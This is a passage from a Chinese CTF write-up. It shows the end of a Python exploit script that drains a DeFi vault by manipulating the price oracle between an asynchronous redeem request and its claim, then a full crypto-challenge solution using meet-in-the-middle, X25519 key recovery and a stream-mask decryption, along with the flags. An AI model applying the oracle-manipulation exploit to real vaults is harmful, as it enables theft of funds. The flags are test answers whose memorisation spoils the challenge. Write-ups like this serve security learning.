187        nonce=w3.eth.get_transaction_count(account.address),
188        chain_id=w3.eth.chain_id,
189    )
190
191    setup = w3.eth.contract(address=Web3.to_checksum_address(info.setup), abi=SETUP_ABI)
192    token_a_addr = setup.functions.tokenA().call()
193    token_b_addr = setup.functions.tokenB().call()
194    token_c_addr = setup.functions.tokenC().call()
195    router_addr = setup.functions.router().call()
196    oracle_addr = setup.functions.oracle().call()
197    vault_addr = setup.functions.vault().call()
198    pair_ab_addr = setup.functions.pairAB().call()
199    pair_bc_addr = setup.functions.pairBC().call()
200
201    token_a = w3.eth.contract(address=token_a_addr, abi=ERC20_ABI)
202    token_b = w3.eth.contract(address=token_b_addr, abi=ERC20_ABI)
203    token_c = w3.eth.contract(address=token_c_addr, abi=ERC20_ABI)
204    router = w3.eth.contract(address=router_addr, abi=ROUTER_ABI)
205    oracle = w3.eth.contract(address=oracle_addr, abi=ORACLE_ABI)
206    pair_ab = w3.eth.contract(address=pair_ab_addr, abi=PAIR_ABI)
207    vault = w3.eth.contract(address=vault_addr, abi=VAULT_ABI)
208
209    print(f"RPC: {info.rpc}")
210    print(f"Setup: {info.setup}")
211    print(f"Player: {info.player}")
212    print(f"Vault before: {vault.functions.totalAssetsLP().call()}")
213
214    send(ctx, token_a.functions.approve(router_addr, MAX_UINT256))
215    send(ctx, token_b.functions.approve(router_addr, MAX_UINT256))
216    send(ctx, token_c.functions.approve(router_addr, MAX_UINT256))
217    send(ctx, pair_ab.functions.approve(vault_addr, MAX_UINT256))
218
219    amt = 1_000 * 10**18
220    send(
221        ctx,
222        router.functions.addLiquidity(
223            token_a_addr,
224            token_b_addr,
225            amt,
226            amt,
227            0,
228            0,
229            account.address,
230            MAX_UINT256,
231        ),
232    )
233
234    lp_balance = pair_ab.functions.balanceOf(account.address).call()
235    send(ctx, vault.functions.deposit(lp_balance, account.address))
236
237    warp(ctx, 301)
238    send(ctx, oracle.functions.update(pair_ab_addr))
239    send(ctx, oracle.functions.update(pair_bc_addr))
240
241    shares = vault.functions.balanceOf(account.address).call()
242    send(ctx, vault.functions.requestRedeem(shares, account.address, account.address))
243
244    token_b_balance = token_b.functions.balanceOf(account.address).call()
245    send(
246        ctx,
247        router.functions.swapExactTokensForTokens(
248            token_b_balance,
249            0,
250            [token_b_addr, token_c_addr],
251            account.address,
252            MAX_UINT256,
253        ),
254    )
255
256    warp(ctx, 301)
257    send(ctx, oracle.functions.update(pair_ab_addr))
258    send(ctx, oracle.functions.update(pair_bc_addr))
259    send(ctx, vault.functions.claimRedeem(0))
260
261    solved = setup.functions.isSolved().call()
262    print(f"Vault after: {vault.functions.totalAssetsLP().call()}")
263    print(f"Solved: {solved}")
264    return solved
265
266
267def main() -> int:
268    io = remote(HOST, PORT)
269    io.recvuntil(b"Choice > ")
270    io.sendline(b"2")
271    io.recvuntil(b"Team token   > ")
272    io.sendline(TEAM_TOKEN)
273    launch = io.recvuntil(b"Choice > ", timeout=40)
274    sys.stdout.buffer.write(launch)
275    sys.stdout.flush()
276
277    info = parse_instance_info(launch)
278    if not exploit(info):
279        io.close()
280        return 1
281
282    io.sendline(b"3")
283    flag_data = io.recvrepeat(20)
284    sys.stdout.buffer.write(flag_data)
285    sys.stdout.flush()
286    io.close()
287    return 0
288
289
290if __name__ == "__main__":
291    sys.exit(main())
```

这份脚本的核心利用其实就几步：

1. 先往 `A/B` 加一点流动性，拿到自己的 LP
2. 把 LP 存进 vault，换成 shares
3. 推进时间 301 秒，更新 oracle，让当前价格进入观测窗口
4. `requestRedeem()` 锁定正常价格快照
5. 把手里剩余的 `TKB` 全砸进 `B/C`
6. 再推进 301 秒，再更新 oracle
7. `claimRedeem()` 用更低的当前 LP 价格去结算

实际打出来的结果是：

- `Vault before: 1099999999999999999999000`
- `Vault after: 1001264449209594574376899`
- `Solved: True`

也就是只通过一笔异步赎回，就把 vault 里的 LP 资产打到了初始值以下。

### FLAG

flag

```
🚩SCTF{w0r!d.3xecut3(3th3r_!p_str1k3);}
```

# Crypto

## Cipher_Chain

### Challenge

> 一次通信结束后，只留下了几份数据文件。
>
> 部分信息隐藏在特殊结构中，而某些结果将成为后续分析的关键。请恢复完整的信息链，并找出最终的秘密。
> A communication session has ended, leaving behind several data files.
>
> Some information is concealed within hidden structures, while certain results become the key to later stages. Reconstruct the entire chain and recover the final secret.
> Hint1：
> 校验矩阵只描述了 `h` 所在的空间，真正有用的限制藏在 `h` 本身：小重量、带符号、有限域。完整枚举不是不可行，而是需要换一种拆法。
>
> Hint2：
> `task2.trace` 不是伪代码，而是工程侧记录。先判断 `burn_counter` 作用在曲线交换之前还是之后；`task2.log` 里的短串只用于确认你是否到达了正确的会话中间态。

### Solution

先看附件，目录很小，只有两段：

- `task1.txt`
- `task2/task2.pub`
- `task2/task2.enc`
- `task2/task2.trace`
- `task2/task2.log`

很明显这是链式题，`task1` 的结果会喂给 `task2`。

#### Task1：先把 h 捞出来

`task1.txt` 里最关键的不是矩阵，而是这两句：

- `h_i ∈ {-1, 0, 1}`
- `sum h_i^2 = 10 mod 65537`

因为模数 `P = 65537` 很大，而且每个 `h_i^2` 只可能是 `0` 或 `1`，所以这个条件其实不是“模意义下等于 10”，而是**恰好有 10 个非零位置**。

然后题目又给了 14 条校验：

text

```
1sum_{i=0}^{29} h_i * G_{i,k} = 0 (mod P),  k = 0..13
```

把它换个说法，就是从 30 个 14 维向量里挑出 10 个，每个前面带 `+1` 或 `-1`，最后和为 0。

一开始我试过两种更“通用”的路子：

- 直接扔给 z3，能建模，但在当前环境里跑得不够利索。
- 想用格去压短向量，结果 `fpylll` 现装会卡在 `gmp.h`。

这题其实不用绕，Hint1 已经说了重点是**小重量 + 带符号**，那就直接 meet-in-the-middle。

如果暴力枚举 10 个位置再给符号，规模大概是：

text

```
1C(30,10) * 2^10
```

这个就比较难看了。

但如果按位置拆成左右两半，各 15 个：

- 左边只预处理重量 `0..5`
- 右边枚举重量 `5..10`
- 因为总重量固定就是 10，所以刚好能拼起来

左半边需要存的状态数其实不大：

这个量级很舒服。

这里的做法就是：

1. 左边预处理所有重量 `0..5` 的“带符号和”，键是 14 维向量和。
2. 右边枚举重量 `5..10` 的“带符号和”。
3. 查左边是否存在它的相反数。
4. 命中后再完整验一次 14 条约束。

附上 `task1` 的核心脚本：

python

```python
1from hashlib import sha256
2from itertools import combinations
3
4P = 65537
5G = [
6    [18691, 60910, 34967, 39973, 19035, 37187, 51866, 9573, 34206, 31837, 36663, 15581, 16422, 57819],
7    [11667, 13751, 41547, 23880, 20585, 12917, 46355, 7717, 32872, 25345, 46220, 13866, 53243, 50805],
8    [16220, 55881, 36631, 57679, 28551, 17162, 3946, 65344, 3212, 42267, 60841, 49880, 44633, 19089],
9    [18901, 39174, 621, 50597, 59452, 31620, 4847, 15944, 43006, 33065, 30463, 22200, 50479, 54631],
10    [5562, 52005, 4351, 52309, 56447, 31193, 1109, 53932, 33312, 60296, 48727, 45487, 14012, 45746],
11    [14137, 27189, 18153, 29961, 33584, 31736, 35565, 45164, 35404, 47563, 7538, 5717, 16223, 47588],
12    [61384, 61685, 9965, 45032, 65201, 9014, 237, 38993, 42652, 41990, 39894, 61007, 57813, 48537],
13    [64524, 24795, 65507, 63038, 23925, 17840, 14111, 43504, 16657, 11821, 16266, 36944, 60398, 11834],
14    [61907, 26569, 40771, 2381, 3826, 65104, 9696, 9018, 5685, 19371, 10720, 1134, 61203, 47979],
15    [15049, 8342, 48238, 59123, 33582, 34156, 11463, 49681, 35010, 63955, 5217, 22094, 19986, 20630],
16    [6615, 65324, 64732, 24921, 22513, 26273, 20066, 43554, 26452, 36830, 39108, 27301, 62641, 38930],
17    [33536, 9116, 37031, 22587, 9266, 41551, 60886, 4721, 32889, 23594, 15054, 48166, 37204, 19804],
18    [24812, 41135, 17852, 53668, 32667, 47429, 27433, 32442, 65336, 25932, 10879, 21650, 57170, 8394],
19    [4853, 12589, 8067, 37380, 55866, 45408, 34310, 15249, 57440, 65209, 53049, 35615, 3078, 53389],
20    [53927, 28336, 14477, 53973, 34114, 58400, 21902, 58044, 57102, 4659, 42054, 28403, 43316, 19665],
21    [56455, 34996, 52442, 26704, 51866, 47535, 13963, 62243, 40958, 26639, 61102, 7399, 19090, 45495],
22    [15207, 40249, 20826, 52120, 63645, 31205, 27664, 45913, 53232, 27295, 29319, 47720, 29428, 24098],
23    [13371, 31134, 21590, 12540, 1310, 30242, 39572, 17281, 1136, 54865, 51987, 28798, 32981, 21754],
24    [52934, 48131, 49531, 52645, 45785, 61527, 31523, 57396, 53987, 4245, 30439, 28850, 3151, 50694],
25    [17642, 39236, 51448, 34064, 1893, 26245, 54401, 39203, 32893, 64504, 43544, 61662, 25172, 53710],
26    [39781, 25361, 59068, 44489, 50656, 36070, 18452, 56882, 35364, 45389, 50422, 37075, 1066, 63646],
27    [31322, 26697, 15921, 55618, 45904, 36628, 23579, 36378, 39279, 16985, 58141, 30542, 8534, 18520],
28    [981, 62758, 61028, 38909, 15957, 57567, 43904, 28628, 4916, 18264, 27691, 26331, 4962, 21442],
29    [14033, 15258, 59479, 40031, 52786, 58473, 1077, 63536, 34589, 17962, 39475, 58188, 59598, 62949],
30    [57557, 27502, 19971, 48769, 37593, 14051, 65119, 34009, 16361, 24215, 15483, 33760, 30667, 18734],
31    [33125, 45057, 2762, 54221, 14400, 52163, 56290, 55758, 29319, 22911, 41430, 9803, 32328, 36539],
32    [13281, 49312, 58537, 55144, 55839, 25697, 30735, 48493, 690, 51848, 1885, 42752, 12001, 6323],
33    [41600, 38021, 35974, 42244, 58381, 15335, 38059, 10903, 53150, 38099, 24342, 19309, 57184, 44134],
34    [16328, 42552, 55551, 7561, 31511, 30047, 378, 13645, 39617, 54418, 64032, 34256, 45779, 28414],
35    [1168, 36534, 32655, 4267, 63187, 22303, 16826, 7277, 11795, 24617, 52005, 38910, 65117, 44813],
36]
37
38ciphertext = bytes.fromhex("9e4647dc0affbb3b65a21037261b2123")
39
40
41def build_half(rows, offset):
42    buckets = {w: {} for w in range(6)}
43    for w in range(6):
44        for comb in combinations(range(len(rows)), w):
45            chosen = [rows[i] for i in comb]
46            for mask in range(1 << w):
47                acc = [0] * 14
48                assign = [0] * 30
49                for bit, idx in enumerate(comb):
50                    sign = 1 if (mask >> bit) & 1 else -1
51                    assign[offset + idx] = sign
52                    row = chosen[bit]
53                    for col in range(14):
54                        acc[col] += sign * row[col]
55                buckets[w][tuple(v % P for v in acc)] = tuple(assign)
56    return buckets
57
58
59left = G[:15]
60right = G[15:]
61left_buckets = build_half(left, 0)
62
63h = None
64for w_right in range(5, 11):
65    need_left = 10 - w_right
66    for comb in combinations(range(len(right)), w_right):
67        chosen = [right[i] for i in comb]
68        for mask in range(1 << w_right):
69            acc = [0] * 14
70            assign_right = [0] * 30
71            for bit, idx in enumerate(comb):
72                sign = 1 if (mask >> bit) & 1 else -1
73                assign_right[15 + idx] = sign
74                row = chosen[bit]
75                for col in range(14):
76                    acc[col] += sign * row[col]
77            target = tuple((-v) % P for v in acc)
78            assign_left = left_buckets[need_left].get(target)
79            if assign_left is None:
80                continue
81            cand = [assign_left[i] + assign_right[i] for i in range(30)]
82            if sum(1 for x in cand if x) != 10:
83                continue
84            if all(sum(cand[i] * G[i][col] for i in range(30)) % P == 0 for col in range(14)):
85                h = cand
86                break
87        if h is not None:
88            break
89    if h is not None:
90        break
91
92print("h =", h)
93
94material = b"Curve_Link_Task1_Hard|P=65537|w=10|h=" + b",".join(str(x).encode() for x in h)
95stream = b""
96counter = 0
97while len(stream) < len(ciphertext):
98    stream += sha256(material + counter.to_bytes(4, "big")).digest()
99    counter += 1
100
101seed = bytes(a ^ b for a, b in zip(ciphertext, stream))
102print("seed =", seed)
103print("seed.hex() =", seed.hex())
```

跑出来就是：

text

```
1h = [0, 1, 0, 0, -1, 1, 0, 0, 0, 1, 0, 0, 0, -1, 0, 0, 0, 1, 0, 0, -1, 0, -1, 0, 0, 0, 1, 0, -1, 0]
2seed = b'aGFjyHX1aWdadade'
3seed.hex() = 6147466a794858316157646164616465
```

到这里第一段已经通了，`task1` 的产物就是：

text

```
1aGFjyHX1aWdadade
```

#### Task2：把 seed 变成会话，再把会话变成明文

继续看 `task2.trace`：

text

```
1curve_link trace
2
3role = client
4peer_key_len = 32
5secret_stage = compress(seed)
6burn_counter = 0xc350
7exchange = montgomery25519
8check = 32d39782e415b6b2
9payload_mode = stream-mask
```

这里最有用的是几件事：

- `peer_key_len = 32`
- `exchange = montgomery25519`
- `secret_stage = compress(seed)`
- `burn_counter = 0xc350`
- `payload_mode = stream-mask`

`montgomery25519` 基本就是在说 X25519。`task2.pub` 也确实是 32 字节。

真正要先判断的是 Hint2 说的那件事：`burn_counter` 到底作用在交换前还是交换后。

我一开始还想先把 `check = 32d39782e415b6b2` 对上某个摘要截断，结果发现这条线不好走。真正好用的判别器是 `task2.log`：

text

```
1session_prefix = 621e27e55f647db4
```

Hint2 已经说得很直白了，这个短串就是用来确认是否到了正确的**会话中间态**。

所以这里直接写一个小探针，去测几种最常见的 `compress(seed)`：

- 原始 `seed`
- `sha256(seed)`
- `sha512(seed)[:32]`
- `base64` 解码后补齐

然后分别测试：

- `burn_counter` 作用在交换前
- `burn_counter` 作用在交换后

对每条分支都算一次 X25519，再看哪条分支的中间态能对上 `task2.log`。

附上探针脚本：

python

```python
1from hashlib import sha256, sha512
2import base64
3
4from cryptography.hazmat.primitives.asymmetric.x25519 import X25519PrivateKey, X25519PublicKey
5
6seed = b"aGFjyHX1aWdadade"
7peer_pub = bytes.fromhex("32451287abcd112233445566778899aabbccddeeff0011223344556677889900")
8target = bytes.fromhex("621e27e55f647db4")
9burn = 0xC350
10
11peer = X25519PublicKey.from_public_bytes(peer_pub)
12
13candidates = {
14    "seed|pad0": seed.ljust(32, b"\x00"),
15    "seed|repeat": (seed * 2)[:32],
16    "sha256(seed)": sha256(seed).digest(),
17    "sha512(seed)[:32]": sha512(seed).digest()[:32],
18}
19
20
21def burn_sha256(x, n):
22    for _ in range(n):
23        x = sha256(x).digest()
24    return x
25
26
27for name, raw in candidates.items():
28    # burn 在交换前
29    pre_priv = burn_sha256(raw, burn)
30    pre_shared = X25519PrivateKey.from_private_bytes(pre_priv).exchange(peer)
31    pre_mid = sha256(pre_shared).digest()[:8]
32    if pre_mid == target:
33        print("[hit] burn before exchange")
34        print("compress =", name)
35        print("priv    =", pre_priv.hex())
36        print("shared  =", pre_shared.hex())
37        print("mid     =", pre_mid.hex())
38
39    # burn 在交换后
40    post_shared = X25519PrivateKey.from_private_bytes(raw).exchange(peer)
41    post_mid = burn_sha256(post_shared, burn)[:8]
42    if post_mid == target:
43        print("[hit] burn after exchange")
44        print("compress =", name)
45        print("shared  =", post_shared.hex())
46        print("mid     =", post_mid.hex())
```

这一步只打中一条合理分支：

text

```
1[hit] burn before exchange
2compress = sha256(seed)
3priv    = b84f291a62a2275bee24a11672aa05d09190feafac1ae0a04b08e4b716517294
4shared  = f192366303a5836ce62ecadf4cf95845281ee8a6582d757cdabd1a57fe952473
5mid     = 621e27e55f647db4
```

这说明链路已经很清楚了：

1. `compress(seed) = sha256(seed)`
2. `burn_counter` 作用在交换之前
3. 用 burn 后的 32 字节私钥去做 X25519
4. `task2.log` 里的短串就是 `sha256(shared)[:8]`

#### 最后一层：恢复 stream-mask

到这里我先做了一件很简单的事：既然 `task2.log` 正好等于 `sha256(shared)[:8]`，那就自然把 `session = sha256(shared)` 当成真正的会话态。

然后 `payload_mode = stream-mask`，`task2.enc` 长度是 36 字节，很像：

- 先从 `session` 派生一个 32 字节掩码
- 然后不够的部分继续重复或扩展

先试了最顺手的几种：

- `mask = sha256(session)`，直接重复
- `mask = sha256(session || counter)` 做计数器扩展
- `mask = sha256(mask)` 链式往后推

结果第一个就出了完整可读的 flag。

核心代码其实就几行：

python

```python
1from hashlib import sha256
2
3task2_ct = bytes.fromhex("6cf6346bf78ab82fbb85f1c358f1f8724ad27c2117d1578ea429faaf559850b756c41750")
4shared = bytes.fromhex("f192366303a5836ce62ecadf4cf95845281ee8a6582d757cdabd1a57fe952473")
5
6session = sha256(shared).digest()
7mask = sha256(session).digest()
8stream = (mask * ((len(task2_ct) + len(mask) - 1) // len(mask)))[:len(task2_ct)]
9flag = bytes(a ^ b for a, b in zip(task2_ct, stream))
10
11print("session =", session.hex())
12print("mask    =", mask.hex())
13print("flag    =", flag)
```

输出：

text

```
1session = 621e27e55f647db45de3639d5e040220206a823be5f98a2ea68de942863cb9d3
2mask    = 3fb5602d8ce9cd5dcde0c3f66dc0c12d28a1094876b933fbcd4ca5cc3cfe0fd3
3flag    = b'SCTF{curve25519_bsuiahduie_cif_diqw}'
```

这里其实也能看出为什么 `task2.log` 比 `check` 更重要：

- `task2.log` 把正确的会话中间态直接钉住了
- 一旦 `session = sha256(shared)` 这个分支被确认，后面的 `stream-mask` 实现就只剩下很少几种常见写法
- 其中 `sha256(session)` 作为 32 字节 mask 循环异或，直接给出完整可读明文

所以最后 `check` 并没有成为必须条件，真正发挥“导航”作用的是 `task2.log`。

#### 完整解题脚本

python

```python
1from hashlib import sha256
2from itertools import combinations
3
4from cryptography.hazmat.primitives.asymmetric.x25519 import (
5    X25519PrivateKey,
6    X25519PublicKey,
7)
8
9P = 65537
10G = [
11    [18691, 60910, 34967, 39973, 19035, 37187, 51866, 9573, 34206, 31837, 36663, 15581, 16422, 57819],
12    [11667, 13751, 41547, 23880, 20585, 12917, 46355, 7717, 32872, 25345, 46220, 13866, 53243, 50805],
13    [16220, 55881, 36631, 57679, 28551, 17162, 3946, 65344, 3212, 42267, 60841, 49880, 44633, 19089],
14    [18901, 39174, 621, 50597, 59452, 31620, 4847, 15944, 43006, 33065, 30463, 22200, 50479, 54631],
15    [5562, 52005, 4351, 52309, 56447, 31193, 1109, 53932, 33312, 60296, 48727, 45487, 14012, 45746],
16    [14137, 27189, 18153, 29961, 33584, 31736, 35565, 45164, 35404, 47563, 7538, 5717, 16223, 47588],
17    [61384, 61685, 9965, 45032, 65201, 9014, 237, 38993, 42652, 41990, 39894, 61007, 57813, 48537],
18    [64524, 24795, 65507, 63038, 23925, 17840, 14111, 43504, 16657, 11821, 16266, 36944, 60398, 11834],
19    [61907, 26569, 40771, 2381, 3826, 65104, 9696, 9018, 5685, 19371, 10720, 1134, 61203, 47979],
20    [15049, 8342, 48238, 59123, 33582, 34156, 11463, 49681, 35010, 63955, 5217, 22094, 19986, 20630],
21    [6615, 65324, 64732, 24921, 22513, 26273, 20066, 43554, 26452, 36830, 39108, 27301, 62641, 38930],
22    [33536, 9116, 37031, 22587, 9266, 41551, 60886, 4721, 32889, 23594, 15054, 48166, 37204, 19804],
23    [24812, 41135, 17852, 53668, 32667, 47429, 27433, 32442, 65336, 25932, 10879, 21650, 57170, 8394],
24    [4853, 12589, 8067, 37380, 55866, 45408, 34310, 15249, 57440, 65209, 53049, 35615, 3078, 53389],
25    [53927, 28336, 14477, 53973, 34114, 58400, 21902, 58044, 57102, 4659, 42054, 28403, 43316, 19665],
26    [56455, 34996, 52442, 26704, 51866, 47535, 13963, 62243, 40958, 26639, 61102, 7399, 19090, 45495],
27    [15207, 40249, 20826, 52120, 63645, 31205, 27664, 45913, 53232, 27295, 29319, 47720, 29428, 24098],
28    [13371, 31134, 21590, 12540, 1310, 30242, 39572, 17281, 1136, 54865, 51987, 28798, 32981, 21754],
29    [52934, 48131, 49531, 52645, 45785, 61527, 31523, 57396, 53987, 4245, 30439, 28850, 3151, 50694],
30    [17642, 39236, 51448, 34064, 1893, 26245, 54401, 39203, 32893, 64504, 43544, 61662, 25172, 53710],
31    [39781, 25361, 59068, 44489, 50656, 36070, 18452, 56882, 35364, 45389, 50422, 37075, 1066, 63646],
32    [31322, 26697, 15921, 55618, 45904, 36628, 23579, 36378, 39279, 16985, 58141, 30542, 8534, 18520],
33    [981, 62758, 61028, 38909, 15957, 57567, 43904, 28628, 4916, 18264, 27691, 26331, 4962, 21442],
34    [14033, 15258, 59479, 40031, 52786, 58473, 1077, 63536, 34589, 17962, 39475, 58188, 59598, 62949],
35    [57557, 27502, 19971, 48769, 37593, 14051, 65119, 34009, 16361, 24215, 15483, 33760, 30667, 18734],
36    [33125, 45057, 2762, 54221, 14400, 52163, 56290, 55758, 29319, 22911, 41430, 9803, 32328, 36539],
37    [13281, 49312, 58537, 55144, 55839, 25697, 30735, 48493, 690, 51848, 1885, 42752, 12001, 6323],
38    [41600, 38021, 35974, 42244, 58381, 15335, 38059, 10903, 53150, 38099, 24342, 19309, 57184, 44134],
39    [16328, 42552, 55551, 7561, 31511, 30047, 378, 13645, 39617, 54418, 64032, 34256, 45779, 28414],
40    [1168, 36534, 32655, 4267, 63187, 22303, 16826, 7277, 11795, 24617, 52005, 38910, 65117, 44813],
41]
42
43TASK1_CT = bytes.fromhex("9e4647dc0affbb3b65a21037261b2123")
44TASK2_PUB = bytes.fromhex("32451287abcd112233445566778899aabbccddeeff0011223344556677889900")
45TASK2_CT = bytes.fromhex("6cf6346bf78ab82fbb85f1c358f1f8724ad27c2117d1578ea429faaf559850b756c41750")
46TASK2_LOG = bytes.fromhex("621e27e55f647db4")
47TASK2_BURN = 0xC350
48
49
50def build_half(rows, offset):
51    buckets = {weight: {} for weight in range(6)}
52    for weight in range(6):
53        for comb in combinations(range(len(rows)), weight):
54            chosen = [rows[idx] for idx in comb]
55            for mask in range(1 << weight):
56                acc = [0] * 14
57                assign = [0] * 30
58                for bit, idx in enumerate(comb):
59                    sign = 1 if (mask >> bit) & 1 else -1
60                    assign[offset + idx] = sign
61                    row = chosen[bit]
62                    for col in range(14):
63                        acc[col] += sign * row[col]
64                key = tuple(value % P for value in acc)
65                buckets[weight][key] = tuple(assign)
66    return buckets
67
68
69def recover_h():
70    left = G[:15]
71    right = G[15:]
72    left_buckets = build_half(left, 0)
73    for weight_right in range(5, 11):
74        need_left = 10 - weight_right
75        for comb in combinations(range(len(right)), weight_right):
76            chosen = [right[idx] for idx in comb]
77            for mask in range(1 << weight_right):
78                acc = [0] * 14
79                assign_right = [0] * 30
80                for bit, idx in enumerate(comb):
81                    sign = 1 if (mask >> bit) & 1 else -1
82                    assign_right[15 + idx] = sign
83                    row = chosen[bit]
84                    for col in range(14):
85                        acc[col] += sign * row[col]
86                target = tuple((-value) % P for value in acc)
87                assign_left = left_buckets[need_left].get(target)
88                if assign_left is None:
89                    continue
90                h = [assign_left[i] + assign_right[i] for i in range(30)]
91                if sum(1 for value in h if value) != 10:
92                    continue
93                if all(sum(h[i] * G[i][col] for i in range(30)) % P == 0 for col in range(14)):
94                    return h
95    raise RuntimeError("failed to recover h")
96
97
98def task1_seed(h):
99    material = b"Curve_Link_Task1_Hard|P=65537|w=10|h=" + b",".join(str(x).encode() for x in h)
100    stream = b""
101    counter = 0
102    while len(stream) < len(TASK1_CT):
103        stream += sha256(material + counter.to_bytes(4, "big")).digest()
104        counter += 1
105    return bytes(a ^ b for a, b in zip(TASK1_CT, stream))
106
107
108def task2_flag(seed):
109    state = sha256(seed).digest()
110    for _ in range(TASK2_BURN):
111        state = sha256(state).digest()
112    shared = X25519PrivateKey.from_private_bytes(state).exchange(
113        X25519PublicKey.from_public_bytes(TASK2_PUB)
114    )
115    session = sha256(shared).digest()
116    if session[:8] != TASK2_LOG:
117        raise RuntimeError("unexpected task2 session prefix")
118    mask = sha256(session).digest()
119    stream = (mask * ((len(TASK2_CT) + len(mask) - 1) // len(mask)))[: len(TASK2_CT)]
120    return shared, session, bytes(a ^ b for a, b in zip(TASK2_CT, stream))
121
122
123def main():
124    h = recover_h()
125    seed = task1_seed(h)
126    shared, session, flag = task2_flag(seed)
127    print("h =", h)
128    print("seed =", seed.decode())
129    print("shared =", shared.hex())
130    print("session_prefix =", session[:8].hex())
131    print("flag =", flag.decode())
132
133
134if __name__ == "__main__":
135    main()
```

输出：

text

```
1h = [0, 1, 0, 0, -1, 1, 0, 0, 0, 1, 0, 0, 0, -1, 0, 0, 0, 1, 0, 0, -1, 0, -1, 0, 0, 0, 1, 0, -1, 0]
2seed = aGFjyHX1aWdadade
3shared = f192366303a5836ce62ecadf4cf95845281ee8a6582d757cdabd1a57fe952473
4session_prefix = 621e27e55f647db4
5flag = SCTF{curve25519_bsuiahduie_cif_diqw}
```

### FLAG

flag

```
🚩SCTF{curve25519_bsuiahduie_cif_diqw}
```
